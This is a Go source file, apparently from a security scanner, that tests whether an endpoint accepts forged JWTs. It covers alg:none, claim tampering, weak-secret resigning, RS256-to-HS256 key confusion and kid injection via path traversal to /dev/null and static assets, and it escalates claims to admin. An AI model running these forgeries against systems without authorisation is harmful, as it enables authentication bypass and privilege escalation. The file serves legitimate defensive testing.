package checks

import (
	"context"
	"encoding/json"
	"errors"
	"net/http"
	"net/url"
	"reflect"
	"regexp"
	"strconv"
	"strings"

	"github.com/cntunglam/rat/internal/config"
	"github.com/cntunglam/rat/internal/finding"
	"github.com/cntunglam/rat/internal/httpengine"
	"github.com/cntunglam/rat/internal/llm"
)

// TokenLocation says how a JWT is carried on a request: as a bearer token in the
// Authorization header (the default), or as a named cookie. It is constructed
// outside this package, so it and its fields are exported.
type TokenLocation struct {
	InCookie   bool
	CookieName string
}

// header returns the request header carrying tok at this location, or nil for an
// empty token (an unauthenticated probe).
func (loc TokenLocation) header(tok string) map[string]string {
	if tok == "" {
		return nil
	}
	if loc.InCookie {
		return map[string]string{"Cookie": loc.CookieName + "=" + tok}
	}
	return map[string]string{"Authorization": "Bearer " + tok}
}

// junkToken is a deliberately malformed token used to prove the endpoint
// rejects garbage credentials (part of the oracle check).
const junkToken = "not.a.valid.jwt"

// bodyShapeEquivalent reports whether two response bodies carry the same shape:
// JSON-equal (order-insensitive) when both parse as JSON, otherwise equal after
// whitespace normalisation. It compares bodies only, not status. accesscontrol.go
// reuses this via equivalent(), so the logic lives in exactly one place.
func bodyShapeEquivalent(a, b finding.CapturedResponse) bool {
	var ja, jb any
	if json.Unmarshal([]byte(a.Body), &ja) == nil && json.Unmarshal([]byte(b.Body), &jb) == nil {
		return reflect.DeepEqual(ja, jb)
	}
	return normalize(a.Body) == normalize(b.Body)
}

// forgeryAttempt is one forged token to replay plus how a successful replay is
// classified. detail names the forgery's key material for the evidence note
// (empty for the families that need none).
type forgeryAttempt struct {
	token    string
	class    string // "alg:none", "claim-tamper", "resign", "key-confusion" or "kid-injection"
	severity string
	detail   string
}

// PublicKeyRef is an operator-supplied public key for the RS256->HS256
// key-confusion forgery: inline PEM text, or a `file://` path to a PEM file (the
// config `jwt_public_key` value, threaded through by the caller). It is resolved
// and validated with config.ParsePublicKeyPEM when the check runs; an empty or
// unusable reference is SKIPPED, never fatal, so a bad key can only cost that
// one forgery family — the rest of the check still runs.
type PublicKeyRef string

// CheckJWTForgery probes whether target accepts a FORGED JWT, which is an
// authentication-bypass / privilege-escalation weakness. It sends only safe GET
// requests.
//
// It first establishes an oracle: the real token must return success-shaped data
// that differs (in body shape) from both the unauthenticated response and a
// junk-token response. Without that contrast the endpoint cannot distinguish a
// forgery from normal behaviour, so no claim is made (an SPA that returns the
// same 200 HTML shell for everything is deliberately NOT an oracle).
//
// With a valid oracle it replays, cheapest family first, and the FIRST forged
// response whose body is equivalent to the authed response yields a finding:
//
//  1. the alg:none spellings (High);
//  2. a tampered-claims-with-stale-signature token (Critical);
//  3. a token resigned with the HS256 secret, when it cracks against the
//     weak-secret list (Critical);
//  4. the RS256->HS256 key-confusion forgery: an HS256 token signed with the
//     target's own PUBLIC key — the operator-supplied publicKeys first, then the
//     key the mined JWKS selects — which a verifier that mistakes its public key
//     for a shared secret accepts (Critical);
//  5. the kid-injection forgeries: HS256 tokens whose "kid" names key material
//     the attacker knows — an empty read (/dev/null and a traversal to it), then
//     an in-scope static asset fetched through the engine (Critical).
//
// Later families acquire their key material lazily, so a forgery proven early
// spends no extra request. If the secret cracked but no replay was accepted, it
// returns an Unverified concern instead. Every finding stays in the
// switch-gated "jwt-forgery" class and never places a token value in evidence.
//
// Deliberately NOT attempted, so they remain review-tier concerns rather than
// findings — neither has a deterministic native oracle available here:
//   - jti replay: re-presenting a captured token proves only that the token is
//     reusable, which is indistinguishable from the server's normal handling of
//     the same live session, so accepting it would risk a false positive;
//   - JWKS spoofing (a tampered jku/kid pointing the verifier at an
//     attacker-served JWKS): proving it needs the target to call back to
//     attacker infrastructure, an out-of-band channel this in-scope, GET-only
//     check does not have.
func CheckJWTForgery(ctx context.Context, eng *httpengine.Engine, target, realToken string, loc TokenLocation, publicKeys ...PublicKeyRef) (finding.Finding, error) {
	parsed, err := parseJWT(realToken)
	if err != nil {
		return finding.Finding{}, nil // nothing to forge from a non-JWT credential
	}

	authed, err := probe(ctx, eng, target, loc.header(realToken))
	if err != nil {
		return finding.Finding{}, err
	}
	unauth, err := probe(ctx, eng, target, loc.header(""))
	if err != nil {
		return finding.Finding{}, err
	}
	junk, err := probe(ctx, eng, target, loc.header(junkToken))
	if err != nil {
		return finding.Finding{}, err
	}

	// Oracle: authed must be success-shaped and distinguishable from both the
	// unauthenticated and junk-token responses, else we cannot prove anything.
	if !isSuccess(authed) ||
		bodyShapeEquivalent(authed.Response, unauth.Response) ||
		bodyShapeEquivalent(authed.Response, junk.Response) {
		return finding.Finding{}, nil
	}

	edit := privilegeEdit(parsed.payload)

	// replayAll replays attempts in order and returns the finding for the first
	// forgery the target ACCEPTS (body-shape-equivalent to the authed response).
	// It is the one replay differential every family is proven by: authed differs
	// from both unauth and junk (established above), and the forged response
	// matches authed.
	replayAll := func(attempts []forgeryAttempt) (finding.Finding, bool, error) {
		for _, a := range attempts {
			forged, err := probe(ctx, eng, target, loc.header(a.token))
			if err != nil {
				return finding.Finding{}, false, err
			}
			if bodyShapeEquivalent(authed.Response, forged.Response) {
				return forgeryFinding(target, realToken, a, authed, unauth, junk, forged), true, nil
			}
		}
		return finding.Finding{}, false, nil
	}

	var attempts []forgeryAttempt
	for _, tok := range parsed.forgeAlgNone() {
		attempts = append(attempts, forgeryAttempt{token: tok, class: "alg:none", severity: "high"})
	}
	if tampered, err := parsed.forgeClaimKeepSig(edit); err == nil {
		attempts = append(attempts, forgeryAttempt{token: tampered, class: "claim-tamper", severity: "critical"})
	}
	secret, cracked := parsed.crackHS256(defaultWeakSecrets)
	if cracked {
		if resigned, err := parsed.forgeHS256Resign(secret, edit); err == nil {
			attempts = append(attempts, forgeryAttempt{token: resigned, class: "resign", severity: "critical"})
		}
	}

	f, accepted, err := replayAll(attempts)
	if err != nil {
		return finding.Finding{}, err
	}
	if accepted {
		return f, nil
	}

	f, accepted, err = replayAll(keyConfusionAttempts(ctx, eng, target, parsed, edit, publicKeys))
	if err != nil {
		return finding.Finding{}, err
	}
	if accepted {
		return f, nil
	}

	f, accepted, err = replayAll(kidInjectionAttempts(ctx, eng, target, parsed, edit, authed.Response.Body, unauth.Response.Body))
	if err != nil {
		return finding.Finding{}, err
	}
	if accepted {
		return f, nil
	}

	if cracked {
		return weakSecretConcern(target), nil
	}
	return finding.Finding{}, nil
}

// probe sends one GET to target with the given headers (nil for no credential).
// A rejection — ErrAuthFailed or a non-2xx status — is NOT a hard error: the
// evidence is returned so the caller can treat it as "rejected". Only transport
// or policy errors propagate.
func probe(ctx context.Context, eng *httpengine.Engine, target string, headers map[string]string) (finding.Evidence, error) {
	ev, err := eng.DoAnonymous(ctx, httpengine.Request{Method: "GET", URL: target, Headers: headers})
	if err != nil {
		if errors.Is(err, httpengine.ErrAuthFailed) {
			return ev, nil
		}
		return finding.Evidence{}, err
	}
	return ev, nil
}

// --- RS256->HS256 key confusion -----------------------------------------------

// jwksPath is the well-known location mined for the target's public keys.
const jwksPath = "/.well-known/jwks.json"

// jwksDoc is a mined JSON Web Key Set; jwkEntry is one key in it. Only the
// members the key-confusion forgery needs are decoded.
type jwksDoc struct {
	Keys []jwkEntry `json:"keys"`
}

type jwkEntry struct {
	Kty string `json:"kty"`
	Kid string `json:"kid"`
	Use string `json:"use"`
	Alg string `json:"alg"`
	N   string `json:"n"`
	E   string `json:"e"`
}

// keyConfusionAttempts builds the RS256->HS256 key-confusion forgeries: HS256
// tokens signed with the target's own PUBLIC key bytes, which a verifier that
// mistakes its public key for a shared HMAC secret accepts as a valid signature.
//
// Key material comes from the operator-supplied references and from the JWKS the
// target publishes at /.well-known/jwks.json (fetched THROUGH the engine, so
// scope, budget and audit apply): the configured references are forged first,
// the JWKS is mined either way (a configured key need not be the one the
// verifier reads), and identical key bytes are forged once. A token whose alg is
// not asymmetric has no public-key verifier to confuse, and a missing or unusable
// key source yields no attempt at all: the family is skipped, never guessed at.
func keyConfusionAttempts(ctx context.Context, eng *httpengine.Engine, target string, t *jwt, edit map[string]any, refs []PublicKeyRef) []forgeryAttempt {
	if alg, _ := t.header["alg"].(string); !isAsymmetricAlg(alg) {
		return nil
	}
	type keySource struct {
		label string
		pem   []byte
	}
	var sources []keySource
	for _, ref := range refs {
		if strings.TrimSpace(string(ref)) == "" {
			continue
		}
		// An unusable configured key (a typo, a file removed after Load, a
		// promptable engagement whose config was never validated) skips THIS
		// source: it must never fail or crash the check.
		pemBytes, err := config.ParsePublicKeyPEM(string(ref))
		if err != nil {
			continue
		}
		sources = append(sources, keySource{label: "configured jwt_public_key", pem: pemBytes})
	}
	if pemBytes, ok := mineJWKSKey(ctx, eng, target, t); ok {
		sources = append(sources, keySource{label: "public key published at " + jwksPath, pem: pemBytes})
	}

	var (
		out  []forgeryAttempt
		seen = map[string]bool{}
	)
	for _, s := range sources {
		if seen[string(s.pem)] {
			continue
		}
		seen[string(s.pem)] = true
		tok, err := t.forgeHS256WithKey(nil, edit, s.pem)
		if err != nil {
			continue
		}
		out = append(out, forgeryAttempt{
			token:    tok,
			class:    "key-confusion",
			severity: "critical",
			detail:   "HS256 signed with the target's own public key (" + s.label + ")",
		})
	}
	return out
}

// mineJWKSKey fetches the target origin's JWKS THROUGH the engine and returns
// the PEM of the RSA signing key the token's "kid" selects. It reports false —
// skipping the key-confusion forgery — when the origin publishes no JWKS, the
// fetch is refused or fails, no key matches, or the match cannot be rebuilt into
// a public key: a missing key source is never a reason to fail the check.
func mineJWKSKey(ctx context.Context, eng *httpengine.Engine, target string, t *jwt) ([]byte, bool) {
	origin, err := originOf(target)
	if err != nil {
		return nil, false
	}
	ev, err := probe(ctx, eng, origin+jwksPath, nil)
	if err != nil || ev.Response.Status != http.StatusOK {
		return nil, false
	}
	var set jwksDoc
	if json.Unmarshal([]byte(ev.Response.Body), &set) != nil {
		return nil, false
	}
	kid, _ := t.header["kid"].(string)
	key := selectJWKSKey(set.Keys, kid)
	if key == nil {
		return nil, false
	}
	pemBytes, err := rsaPublicKeyPEM(key.N, key.E)
	if err != nil {
		return nil, false
	}
	return pemBytes, true
}

// selectJWKSKey picks the RSA signing key the token's "kid" names. When the
// token carries no "kid" the set must hold exactly ONE candidate, so the choice
// stays deterministic: an ambiguous set is refused rather than guessed.
func selectJWKSKey(keys []jwkEntry, kid string) *jwkEntry {
	var candidates []*jwkEntry
	for i := range keys {
		k := &keys[i]
		if k.Kty != "RSA" || k.N == "" || k.E == "" {
			continue
		}
		if k.Use != "" && k.Use != "sig" {
			continue
		}
		if k.Alg != "" && !isAsymmetricAlg(k.Alg) {
			continue
		}
		if kid != "" {
			if k.Kid == kid {
				return k
			}
			continue
		}
		candidates = append(candidates, k)
	}
	if kid != "" || len(candidates) != 1 {
		return nil
	}
	return candidates[0]
}

// originOf returns target's scheme://host origin, or an error when target is not
// an absolute http(s) URL.
func originOf(target string) (string, error) {
	u, err := url.Parse(target)
	if err != nil || u.Host == "" || (u.Scheme != "http" && u.Scheme != "https") {
		return "", errors.New("jwt: target is not an absolute http(s) URL")
	}
	return u.Scheme + "://" + u.Host, nil
}

// --- kid injection ------------------------------------------------------------

// kidTraversal is the directory-traversal prefix a "kid" value uses to reach the
// filesystem root from a verifier that joins "kid" onto a base directory.
const kidTraversal = "../../../../../../"

// assetRefRe finds the src/href references in a captured response body: the
// static assets the target itself serves, which is where the known bytes of a
// "kid" target come from.
var assetRefRe = regexp.MustCompile(`(?i)\b(?:src|href)\s*=\s*["']([^"'<>]+)["']`)

// staticAssetExts are the extensions treated as static, byte-stable assets: the
// files a "kid" read can safely name (a dynamic response would not hold the same
// bytes the verifier reads).
var staticAssetExts = []string{".js", ".mjs", ".css", ".map", ".png", ".jpg", ".jpeg", ".gif", ".ico", ".svg", ".woff", ".woff2", ".ttf", ".txt"}

// Bounds on asset mining: a captured body can reference hundreds of assets and
// each candidate costs at most one fetch.
const (
	maxAssetRefs    = 8
	maxAssetFetches = 2
	// maxAssetBytes mirrors the httpengine evidence-body cap (1 MiB): a body at
	// the cap may be truncated, and truncated bytes are useless as known-key
	// HMAC material (the forgery could never match), so such candidates are
	// skipped instead of producing a guaranteed-failed attempt.
	maxAssetBytes = 1 << 20
)

// kidInjectionAttempts builds the "kid" injection forgeries: HS256 tokens whose
// "kid" header names key material the attacker knows, so a verifier that reads
// the named file (or fetches the named URL) checks the signature against bytes
// the attacker chose. Two families, cheapest first:
//
//   - empty key: "kid" spellings that resolve to an empty read — /dev/null and a
//     traversal to it — signed with an empty key (no request needed);
//   - known bytes: a static asset the target itself references, fetched through
//     the engine so its bytes are known, with "kid" set to the asset's path and
//     to a traversal spelling of it.
//
// Only the target's own origin is ever a candidate: a reference to another host
// is refused BEFORE any fetch. The engine remains the authority on scope (its
// check is host-based), so this origin comparison is the tighter guard that also
// keeps a refused candidate from costing a request.
func kidInjectionAttempts(ctx context.Context, eng *httpengine.Engine, target string, t *jwt, edit map[string]any, bodies ...string) []forgeryAttempt {
	var out []forgeryAttempt
	add := func(kid string, key []byte, keyDesc string) {
		tok, err := t.forgeHS256WithKey(map[string]any{"kid": kid}, edit, key)
		if err != nil {
			return
		}
		out = append(out, forgeryAttempt{
			token:    tok,
			class:    "kid-injection",
			severity: "critical",
			detail:   `kid="` + kid + `" resolves to ` + keyDesc,
		})
	}
	add("/dev/null", nil, "an empty key read")
	add(kidTraversal+"dev/null", nil, "an empty key read")

	asset, ok := mineStaticAsset(ctx, eng, target, bodies)
	if !ok {
		return out
	}
	known := "the known bytes of the in-scope static asset " + asset.path
	add(asset.path, asset.bytes, known)
	add(kidTraversal+strings.TrimPrefix(asset.path, "/"), asset.bytes, known)
	return out
}

// assetCandidate is one in-scope static asset whose bytes are known.
type assetCandidate struct {
	path  string // URL path of the asset, used as the injected "kid"
	bytes []byte // the fetched asset body, used as the HMAC key
}

// mineStaticAsset returns the first asset referenced by bodies that lives on the
// target's own origin, fetched through the engine (scope, budget and audit
// apply). It reports false when no asset is referenced, every candidate is
// off-origin (refused before any fetch) or unreadable, or the asset body is empty
// (an empty key would only duplicate the /dev/null attempt). At most
// maxAssetRefs references are examined and maxAssetFetches fetches are sent.
func mineStaticAsset(ctx context.Context, eng *httpengine.Engine, target string, bodies []string) (assetCandidate, bool) {
	base, err := url.Parse(target)
	if err != nil || base.Host == "" {
		return assetCandidate{}, false
	}
	refs, fetches := 0, 0
	for _, body := range bodies {
		for _, m := range assetRefRe.FindAllStringSubmatch(body, maxAssetRefs) {
			if refs >= maxAssetRefs {
				return assetCandidate{}, false
			}
			refs++
			ref, err := url.Parse(strings.TrimSpace(m[1]))
			if err != nil || !hasStaticExt(ref.Path) {
				continue
			}
			abs := base.ResolveReference(ref)
			if abs.Scheme != base.Scheme || abs.Host != base.Host {
				continue // off-origin: refused here, before any fetch
			}
			if fetches >= maxAssetFetches {
				continue
			}
			fetches++
			ev, err := probe(ctx, eng, abs.String(), nil)
			if err != nil || ev.Response.Status != http.StatusOK || ev.Response.Body == "" {
				continue
			}
			if len(ev.Response.Body) >= maxAssetBytes {
				continue // at the engine evidence cap: possibly truncated, unusable as key bytes
			}
			return assetCandidate{path: abs.Path, bytes: []byte(ev.Response.Body)}, true
		}
	}
	return assetCandidate{}, false
}

// hasStaticExt reports whether path names a static asset by its file extension.
func hasStaticExt(path string) bool {
	lower := strings.ToLower(path)
	for _, ext := range staticAssetExts {
		if strings.HasSuffix(lower, ext) {
			return true
		}
	}
	return false
}

// privilegeEdit chooses one claim edit that asserts higher privilege or a
// different identity: flip "role" to admin when present, else bump the first
// identity claim found. It never edits "jti" or other session-binding claims.
func privilegeEdit(payload map[string]any) map[string]any {
	if _, ok := payload["role"]; ok {
		return map[string]any{"role": "admin"}
	}
	for _, k := range []string{"sub", "id", "user_id", "uid", "username"} {
		if v, ok := payload[k]; ok {
			return map[string]any{k: bumpClaim(v)}
		}
	}
	// No identity claim to bump: assert an admin role anyway.
	return map[string]any{"role": "admin"}
}

// bumpClaim returns a changed value for an identity claim: incremented when it is
// (or looks like) a number, otherwise a distinct string.
func bumpClaim(v any) any {
	switch t := v.(type) {
	case float64:
		return t + 1
	case string:
		if n, err := strconv.Atoi(t); err == nil {
			return strconv.Itoa(n + 1)
		}
		return t + "-forged"
	default:
		return v
	}
}

// forgeryFinding builds the Critical/High finding for an accepted forgery. It
// records the proof (authed vs forged match, unauth + junk rejected) WITHOUT the
// token value: evidence carries only method, redacted URL, and response status +
// body.
func forgeryFinding(target, realToken string, a forgeryAttempt, authed, unauth, junk, forged finding.Evidence) finding.Finding {
	red := llm.RedactURL(target)
	// A target may reflect the submitted or a canonical token in its response body
	// (an echo/debug endpoint, or a profile that returns the user's session token).
	// Scrub the real and the accepted forged token from every stored body so no
	// token value is persisted in evidence.
	toks := []string{realToken, a.token}
	desc := a.class
	if a.detail != "" {
		desc += ": " + a.detail
	}
	return finding.Finding{
		Title:       forgeryTitle(a.class),
		Class:       "jwt-forgery",
		Severity:    a.severity,
		Endpoint:    red,
		Consequence: forgeryConsequence(a.class),
		Remediation: "Verify the JWT signature with a strong secret or asymmetric key on every request, reject the \"none\" algorithm, and pin the expected algorithm. Treat any token whose signature does not verify as unauthenticated.",
		Evidence: []finding.Evidence{
			redactedEvidence("authenticated probe with the real token returned success-shaped data", red, authed, toks...),
			redactedEvidence("unauthenticated probe (no token) was rejected", red, unauth, toks...),
			redactedEvidence("junk-token probe was rejected", red, junk, toks...),
			redactedEvidence("forged token ("+desc+") was accepted: response is body-shape-equivalent to the authenticated response", red, forged, toks...),
		},
	}
}

// weakSecretConcern reports a cracked HS256 secret whose forgery replay was not
// accepted: strong evidence of a weak signing key, but unproven as an active
// bypass, so it is surfaced as a concern for manual verification.
func weakSecretConcern(target string) finding.Finding {
	red := llm.RedactURL(target)
	return finding.Finding{
		Title:        "JWT signed with a weak/guessable secret",
		Class:        "jwt-forgery",
		Severity:     "high",
		Endpoint:     red,
		Unverified:   true,
		Verification: "concern",
		Consequence:  "The JWT's HMAC signature matched a secret from a common weak-secret list, so an attacker who guesses the same secret can mint valid tokens for any identity.",
		Remediation:  "Rotate the signing key to a long, random, high-entropy secret (or an asymmetric key) and invalidate tokens signed with the old secret.",
		Evidence: []finding.Evidence{{
			Note: "JWT signed with a weak secret; forgery replay not accepted — manually verify whether token forgery grants access at " + red,
		}},
	}
}

// redactedEvidence captures a probe's outcome without leaking the token: the
// request is reduced to method + redacted URL (no Authorization/Cookie header),
// and only the response status and body are kept — with any of the sensitive
// token values scrubbed from the body, since a reflecting endpoint can echo a
// token into the response.
func redactedEvidence(note, redactedURL string, ev finding.Evidence, scrub ...string) finding.Evidence {
	return finding.Evidence{
		Request:  finding.CapturedRequest{Method: "GET", URL: redactedURL},
		Response: finding.CapturedResponse{Status: ev.Response.Status, Body: scrubTokens(ev.Response.Body, scrub)},
		Note:     note,
	}
}

// scrubTokens replaces every non-empty token value in s with a marker, so a
// reflected real or forged JWT is never persisted in stored evidence.
func scrubTokens(s string, toks []string) string {
	for _, t := range toks {
		if t != "" {
			s = strings.ReplaceAll(s, t, "[REDACTED jwt]")
		}
	}
	return s
}

func forgeryTitle(class string) string {
	switch class {
	case "alg:none":
		return "JWT forgery accepted: alg:none (unsigned token)"
	case "claim-tamper":
		return "JWT forgery accepted: tampered claims with an unverified signature"
	case "resign":
		return "JWT forgery accepted: token resigned with a weak secret"
	case "key-confusion":
		return "JWT forgery accepted: algorithm confusion (HS256 signed with the public key)"
	case "kid-injection":
		return "JWT forgery accepted: kid injection (signature key chosen by the attacker)"
	default:
		return "JWT forgery accepted"
	}
}

func forgeryConsequence(class string) string {
	switch class {
	case "alg:none":
		return "The endpoint accepted an unsigned (alg:none) JWT, so anyone can mint a token with arbitrary claims and bypass authentication."
	case "claim-tamper":
		return "The endpoint accepted a JWT whose claims were tampered with while keeping a now-invalid signature, so its signature is not verified and any identity or privilege can be forged."
	case "resign":
		return "The endpoint accepted a JWT resigned with a guessed weak secret and a modified identity/privilege claim, so an attacker can forge tokens for any user, including administrators."
	case "key-confusion":
		return "The endpoint accepted an HS256 JWT signed with its own public key and a modified identity/privilege claim, so it uses public key material as a shared secret and an attacker can forge tokens for any user, including administrators."
	case "kid-injection":
		return "The endpoint accepted an HS256 JWT whose \"kid\" header selected key material an attacker knows (an empty read or a public static asset) and a modified identity/privilege claim, so it derives its verification key from attacker-controlled input and any identity or privilege can be forged."
	default:
		return "The endpoint accepted a forged JWT, allowing authentication bypass or privilege escalation."
	}
}
